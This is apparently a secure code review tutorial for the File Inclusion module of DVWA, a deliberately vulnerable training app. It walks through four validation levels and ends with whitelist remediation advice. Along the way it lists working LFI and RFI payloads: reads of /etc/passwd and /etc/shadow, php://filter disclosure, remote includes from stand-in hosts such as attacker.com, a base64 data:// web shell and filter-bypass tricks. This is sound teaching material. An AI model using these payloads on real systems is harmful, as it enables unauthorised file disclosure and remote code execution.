# **Secure Code Review: DVWA File Inclusion Module**

Welcome back. This review covers the File Inclusion module, which includes Local File Inclusion (LFI) and Remote File Inclusion (RFI). Each vulnerable file is examined line by line, followed by the bypass techniques that defeat it, and then a verdict.

> **Background:** File inclusion vulnerabilities occur when an application accepts a user-supplied file path and passes it to `include()`. If the input is not validated, an attacker can include local files (LFI, such as `/etc/passwd`, logs, or configuration files) or remote files (RFI, such as `http://attacker.com/shell.txt`), which can lead to remote code execution. In DVWA, the `include()` call lives in `include.php`. The four files reviewed here form the validation layer that decides whether user input is passed through.

---

## **`low.php`: No Validation**

This file accepts user input without any checks.

```php
<?php

// The page we wish to display
$file = $_GET[ 'page' ]; // Reads the "page" parameter from the URL with no checks or filtering

?>
```

The value of `$file` is passed to `include.php`, which calls `include($file)`. This allows any file path supplied by the user to be included.

**Example payloads:**

```php
// LFI: read local files
?page=/etc/passwd
?page=../../../../etc/passwd
?page=/var/www/html/config.php

// php://filter: disclose source code without executing it
?page=php://filter/convert.base64-encode/resource=index.php

// RFI: remote file inclusion (if allow_url_include=On)
?page=http://attacker.com/shell.txt
?page=https://evil.example/pwn.php

// data://: code execution without an external server (if allow_url_include=On)
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+

// Log poisoning leading to LFI and RCE
?page=/var/log/apache2/access.log
```

| Line | Behavior | Risk |
| :--- | :--- | :--- |
| `$file = $_GET['page'];` | Takes the `page` value from the URL | No validation, so the user controls the entire file path |
| `?>` | End of file | No `basename()`, whitelist, `realpath()` check, or prefix filter is applied |

**Verdict:** **Critical.** This file permits LFI, RFI, `php://filter` disclosure, and log-poisoning RCE. The main protection is `allow_url_include` being disabled, and even then LFI alone can expose configuration files, SSH keys, and logs.

---

## **`medium.php`: Blacklist Filtering**

This file attempts to block two patterns: protocol prefixes and directory traversal sequences.

```php
<?php

// The page we wish to display
$file = $_GET[ 'page' ]; // Reads the page parameter with no validation yet

// Input validation
$file = str_replace( array( "http://", "https://" ), "", $file ); // Removes "http://" and "https://" to block RFI
$file = str_replace( array( "../", "..\\" ), "", $file ); // Removes "../" and "..\" to block directory traversal

?>
```

This is a **blacklist** approach. It removes specific strings it considers dangerous, which cannot cover every possible malicious input.

**Bypass 1: Absolute paths need no traversal sequence**

The filter removes `../`, but absolute paths do not require it:

```text
?page=/etc/passwd
?page=/var/log/auth.log
?page=/proc/self/environ
```

**Bypass 2: Nested replacement**

`str_replace` runs once. If a forbidden sequence is nested inside itself, removing the inner copy leaves a valid one behind:

```text
?page=....//....//....//etc/passwd
```

When `../` is removed from `....//`, the remaining characters form `../` again. Three of these sequences restore a full traversal path.

**Bypass 3: Reconstructed RFI scheme**

```text
?page=hthttp://tp://attacker.com/shell.txt
```

Removing the inner `http://` leaves `http://attacker.com/shell.txt`, which delivers the RFI payload.

**Bypass 4: Wrappers other than HTTP**

The filter only removes `http://` and `https://`, so the following pass through unchanged:

```text
?page=ftp://attacker.com/shell.txt
?page=php://filter/convert.base64-encode/resource=index.php
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
?page=file:///etc/passwd
?page=expect://id
```

| Line | Behavior | Remaining weakness |
| :--- | :--- | :--- |
| `$file = $_GET['page'];` | Reads user input | Still unvalidated at this point |
| `str_replace(["http://","https://"], "", $file)` | Removes two protocol strings | Other wrappers pass; nested `hthttp://tp://` reconstructs |
| `str_replace(["../","..\\"], "", $file)` | Removes two traversal strings | Absolute paths need no `../`; `....//` collapses to `../` |

**Verdict:** **High risk.** LFI remains trivial, and RFI is possible through a nested-scheme trick or a non-HTTP wrapper. The filter appears protective but does not provide meaningful security.

---

## **`high.php`: Prefix Check**

This file uses `fnmatch` to validate input, which is more restrictive than the previous levels but still insufficient.

```php
<?php

// The page we wish to display
$file = $_GET[ 'page' ]; // Reads the page parameter

// Input validation
if( !fnmatch( "file*", $file ) && $file != "include.php" ) { // Rejects input unless it starts with "file" or equals "include.php"
	// This isn't the page we want!
	echo "ERROR: File not found!"; // Returns a generic error
	exit;
}

?>
```

`fnmatch("file*", $file)` returns true when `$file` begins with the literal string `file`. The check therefore accepts any input with that prefix, or the exact value `include.php`.

This is a **prefix check**, not a whitelist. Any input that begins with `file` is accepted.

**Bypass: the `file://` stream wrapper**

PHP supports the `file://` wrapper for local filesystem access. Because the string begins with `file`, it passes validation:

```text
?page=file:///etc/passwd
?page=file:///var/www/html/config.php
?page=file:///etc/shadow
?page=file://C:/Windows/win.ini
```

`fnmatch("file*", "file:///etc/passwd")` returns true, so the input passes. The subsequent `include()` then reads the local file. This achieves LFI without any traversal sequence or encoding.

**Why RFI is mostly blocked at this level**

Remote URLs begin with `http://`, `https://`, or `ftp://`, and `data://` begins with `data`. None of these match the `file` prefix, so RFI is effectively blocked. LFI through `file://` remains open. On very old PHP versions (before 5.3.4), null-byte tricks such as `file1.php%00` could extend this further, but modern PHP versions do not allow this.

| Line | Behavior | Remaining weakness |
| :--- | :--- | :--- |
| `$file = $_GET['page'];` | Reads user input | Unvalidated at this point |
| `if( !fnmatch("file*", $file) && $file != "include.php" )` | Rejects input unless it starts with `file` or equals `include.php` | Prefix-only check; any wrapper beginning with `file` passes, including `file:///etc/passwd` |
| `echo "ERROR: File not found!"; exit;` | Stops processing on failure | Sound behavior, but the failure condition is easy to avoid |

**Verdict:** **Medium-high risk.** RFI is blocked, but LFI remains open through the `file://` wrapper. The `fnmatch` check validates only the start of the string, not the full value.

---

## **`impossible.php`: Whitelist Validation**

This file uses a whitelist with exact matching, which is the recommended approach.

```php
<?php

// The page we wish to display
$file = $_GET[ 'page' ]; // Reads the page parameter

// Only allow include.php or file{1..3}.php
$configFileNames = [
    'include.php', // Explicitly allowed file
    'file1.php',   // Explicitly allowed file
    'file2.php',   // Explicitly allowed file
    'file3.php',   // Explicitly allowed file
]; // The whitelist defines the entire security model

if( !in_array($file, $configFileNames) ) { // Rejects any input that does not exactly match an allowed filename
    // This isn't the page we want!
    echo "ERROR: File not found!"; // Generic error message with no information disclosure
    exit; // Stops processing
}

?>
```

| Defense | Behavior | Benefit |
| :--- | :--- | :--- |
| `$configFileNames` array | Hardcoded list of four allowed files | Only explicitly permitted files can be included |
| `in_array($file, $configFileNames)` | Exact string comparison | No patterns, prefixes, or wildcards. `file:///etc/passwd` does not equal `file1.php`, so it is rejected |
| `!in_array(...)` | Rejects anything not on the list | Default-deny behavior |

**Bypass attempts that fail against this file:**

- `file:///etc/passwd`: not in the array, so it is rejected. The `file://` technique that defeats `high.php` requires a prefix match, and this file requires an exact match.
- `....//....//etc/passwd`: not in the array, so it is rejected.
- `hthttp://tp://evil`: not in the array, so it is rejected.
- `php://filter/...`: not in the array, so it is rejected.
- `../../etc/passwd`: not in the array, so it is rejected.

Only the four filenames in the array can pass: `include.php`, `file1.php`, `file2.php`, and `file3.php`.

**Recommendations:**

- `in_array()` without the third argument uses loose comparison. In this case, it is safe because all array values are non-numeric strings. Still, best practice is to pass `true` as the third argument for strict comparison: `in_array($file, $configFileNames, true)`.
- Accessing `$_GET['page']` without an `isset()` check produces an "undefined array key" warning when the parameter is missing. This affects stability, not security.

**Verdict:** **Secure.** The whitelist uses exact matching with default-deny behavior. This is the pattern to follow.

---

## **Summary**

| File | Validation style | LFI | RFI | Bypass that defeats it |
| :--- | :--- | :--- | :--- | :--- |
| `low.php` | None | Open | Open | `?page=/etc/passwd`, `?page=http://evil/shell.txt` |
| `medium.php` | Blacklist (two strings) | Open | Bypassable | `/etc/passwd` (absolute path), `....//`, `hthttp://tp://` |
| `high.php` | Prefix check (`fnmatch`) | Open | Blocked | `?page=file:///etc/passwd` |
| `impossible.php` | **Whitelist (exact match)** | Blocked | Blocked | None |

---

## **Key Takeaway**

Never pass unfiltered user input to `include()`. If dynamic inclusion is necessary, use a whitelist with exact matching. Blacklists, prefix checks, and regular expressions all attempt to describe malicious input, and attackers can find inputs the rules do not anticipate, including `file://`, `php://`, `data://`, `ftp://`, absolute paths, nested sequences, and null bytes. The `impossible.php` approach avoids this by asking whether the input is one of the approved files, rather than whether it appears malicious.

**Additional recommendation:** An associative array mapping keys to filenames (for example, `$pages = ['home' => 'home.php', 'about' => 'about.php']`) is stronger still. The user supplies a key, and the server resolves it to a filename, so user input never directly determines a file path.